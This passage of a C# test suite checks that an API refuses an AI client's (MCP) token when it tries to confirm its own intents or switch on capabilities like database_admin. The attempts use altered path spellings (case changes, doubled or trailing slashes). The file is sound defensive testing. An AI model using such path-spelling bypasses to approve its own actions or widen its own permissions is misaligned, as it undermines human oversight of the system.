        return (res.StatusCode, await res.Content.ReadAsStringAsync());
    }

    [Theory]
    [InlineData("POST", "/api/mcp/intents/x/confirm")]
    [InlineData("POST", "/api/mcp/intents/x/confirm/")]
    [InlineData("POST", "/API/MCP/INTENTS/x/CONFIRM")]
    [InlineData("POST", "/api/mcp/intents/x/confirm//")]
    [InlineData("POST", "/api//mcp/intents/x/confirm")]
    [InlineData("POST", "//api/mcp/intents/x/confirm")]
    public async Task Mcp_token_cannot_confirm_intents_through_any_path_spelling(string method, string path)
    {
        await using var d = await StartAsync();
        d.Settings.Set("mcp", "capabilities.unlisted_routes", "true");
        var (status, _) = await SendAsync(d.Client, method, path, McpToken, "{}");
        Assert.True(status is HttpStatusCode.Forbidden or HttpStatusCode.NotFound, $"{method} {path} answered {(int)status}");
    }

    [Theory]
    [InlineData("/api/settings")]
    [InlineData("/api/settings/")]
    [InlineData("/API/Settings")]
    [InlineData("/api//settings")]
    [InlineData("//api/settings")]
    public async Task Mcp_token_cannot_flip_a_capability_through_any_path_spelling(string path)
    {
        await using var d = await StartAsync();
        d.Settings.Set("mcp", "capabilities.settings_operator", "true");
        d.Settings.Set("mcp", "capabilities.unlisted_routes", "true");
        var (status, _) = await SendAsync(d.Client, "PUT", path, McpToken, """{"mcp.capabilities.database_admin":"true"}""");
        Assert.True(status is HttpStatusCode.Forbidden or HttpStatusCode.NotFound, $"PUT {path} answered {(int)status}");
    }

    [Theory]
    [InlineData("POST", "/api/services/httpd/config", "service_config")]
    [InlineData("POST", "/api/services/httpd/config/", "service_config")]
    [InlineData("POST", "/Api/Hosts/Restore/", "hosts_file")]
    [InlineData("POST", "/api/node/sites/a.loc/start", "node_process")]
    [InlineData("GET", "/api/does-not-exist", "unlisted_routes")]
    [InlineData("PUT", "/api/sites/a.loc", "site_advanced_fields", """{"domain":"a.loc","httpPort":8080}""")]
    public async Task Disabled_capabilities_answer_the_documented_payload(string method, string path, string capability, string body = "{}")
    {
        await using var d = await StartAsync();
        (var status, body) = await SendAsync(d.Client, method, path, McpToken, body);
        Assert.Equal(HttpStatusCode.Forbidden, status);
        using var doc = JsonDocument.Parse(body);
        Assert.Equal("mcp_capability_disabled", doc.RootElement.GetProperty("error").GetString());
        Assert.Equal(capability, doc.RootElement.GetProperty("capability").GetString());
        Assert.Contains("Settings → AI clients (MCP)", doc.RootElement.GetProperty("hint").GetString());
    }

    [Fact]
    public async Task An_enabled_capability_reaches_the_route_once_the_intent_is_approved()
    {
        await using var d = await StartAsync();
        d.Settings.Set("mcp", "capabilities.node_process", "true");

        // Enabled, but no approved intent yet.
        var (status, body) = await SendAsync(d.Client, "POST", "/api/node/sites/app.loc/start", McpToken, "{}");
        Assert.Equal(HttpStatusCode.Forbidden, status);
        Assert.Contains("intent_rejected", body);

        var validator = Mock.Get(d.App.Services.GetRequiredService<IDeployIntentValidator>());
        validator.Setup(x => x.ValidateAndConsumeAsync("approved.intent.sig", "node_process", "app.loc", "*mcp*", false, It.IsAny<CancellationToken>()))
            .ReturnsAsync(IntentValidationResult.Allow());
        using var req = new HttpRequestMessage(HttpMethod.Post, d.Client.BaseAddress + "api/node/sites/app.loc/start")
        {
            Content = new StringContent("{}", Encoding.UTF8, "application/json"),
        };
        req.Headers.Authorization = new AuthenticationHeaderValue("Bearer", McpToken);
        req.Headers.Add("X-Intent-Token", "approved.intent.sig");
        using var res = await d.Client.SendAsync(req);
        Assert.Equal(HttpStatusCode.OK, res.StatusCode);
    }

    [Theory]
    [InlineData("GET", "/api/sites", null)]
    [InlineData("GET", "/api/sites/", null)]
    [InlineData("POST", "/api/sites", """{"domain":"a.loc","phpVersion":"8.3"}""")]
    [InlineData("PUT", "/api/settings", """{"ports.http":"8080"}""")]
    [InlineData("PUT", "/api/settings/", """{"ports.http":"8080"}""")]
    [InlineData("POST", "/api/mcp/intents", "{}")]
    [InlineData("POST", "/api/mcp/intents/confirm-request", "{}")]
    [InlineData("POST", "/api/services/httpd/start", null)]
    [InlineData("PUT", "/api/sites/a.loc", """{"domain":"a.loc","phpVersion":"8.3"}""")]
    public async Task Mcp_token_reaches_always_allowed_routes_by_default(string method, string path, string? body)
    {
        await using var d = await StartAsync();
        Assert.Equal(HttpStatusCode.OK, (await SendAsync(d.Client, method, path, McpToken, body)).Status);
    }

    [Theory]
    [InlineData("POST", "/api/services/httpd/config")]
    [InlineData("POST", "/api/hosts/restore")]
    [InlineData("PUT", "/api/settings")]
    [InlineData("POST", "/api/mcp/intents/x/confirm")]
    public async Task Gui_token_is_not_limited_by_mcp_capabilities(string method, string path)
    {
        await using var d = await StartAsync();
        Assert.Equal(HttpStatusCode.OK, (await SendAsync(d.Client, method, path, GuiToken, """{"mcp.capabilities.hosts_file":"true"}""")).Status);
    }

    [Theory]
    [InlineData("GET", "/api/sites", null)]
    [InlineData("POST", "/api/sites", """{"domain":"a.loc","phpVersion":"8.3"}""")]
    [InlineData("PUT", "/api/settings", """{"ports.http":"8080"}""")]
    [InlineData("POST", "/api/services/httpd/start", null)]
    [InlineData("POST", "/api/mcp/intents", "{}")]
    [InlineData("GET", "/api/does-not-exist", null)]
    [InlineData("GET", "//API/sites/", null)]
    public async Task Mcp_token_is_refused_everywhere_while_mcp_is_off(string method, string path, string? body)
    {
        await using var d = await StartAsync(mcpEnabled: false);
        // Even with every capability switched on, the master switch wins.
        foreach (var c in McpCapabilities.All) d.Settings.Set("mcp", "capabilities." + c.Id, "true");

        var (status, json) = await SendAsync(d.Client, method, path, McpToken, body);

        Assert.Equal(HttpStatusCode.Forbidden, status);
        using var doc = JsonDocument.Parse(json);
        Assert.Equal("mcp_disabled", doc.RootElement.GetProperty("error").GetString());
        Assert.Equal(McpEndpoints.McpDisabledHint, doc.RootElement.GetProperty("hint").GetString());
    }

    [Fact]
    public async Task Turning_mcp_off_cuts_a_running_client_and_turning_it_on_restores_it()
    {
        await using var d = await StartAsync();
        Assert.Equal(HttpStatusCode.OK, (await SendAsync(d.Client, "GET", "/api/sites", McpToken)).Status);

        d.Settings.Set("mcp", "enabled", "false");
        Assert.Equal(HttpStatusCode.Forbidden, (await SendAsync(d.Client, "GET", "/api/sites", McpToken)).Status);
        // The GUI token is not affected by the MCP switch.
        Assert.Equal(HttpStatusCode.OK, (await SendAsync(d.Client, "GET", "/api/sites", GuiToken)).Status);

        d.Settings.Set("mcp", "enabled", "true");
        Assert.Equal(HttpStatusCode.OK, (await SendAsync(d.Client, "GET", "/api/sites", McpToken)).Status);
    }

    [Theory]
    [InlineData("/api/sites")]
    [InlineData("//api/sites")]
    [InlineData("/API/sites")]
    public async Task Requests_without_a_token_are_refused_for_every_path_spelling(string path)
    {
        await using var d = await StartAsync();
        var (status, _) = await SendAsync(d.Client, "GET", path, "wrong-token");
        Assert.True(status is HttpStatusCode.Unauthorized or HttpStatusCode.NotFound, $"GET {path} answered {(int)status}");
    }
}
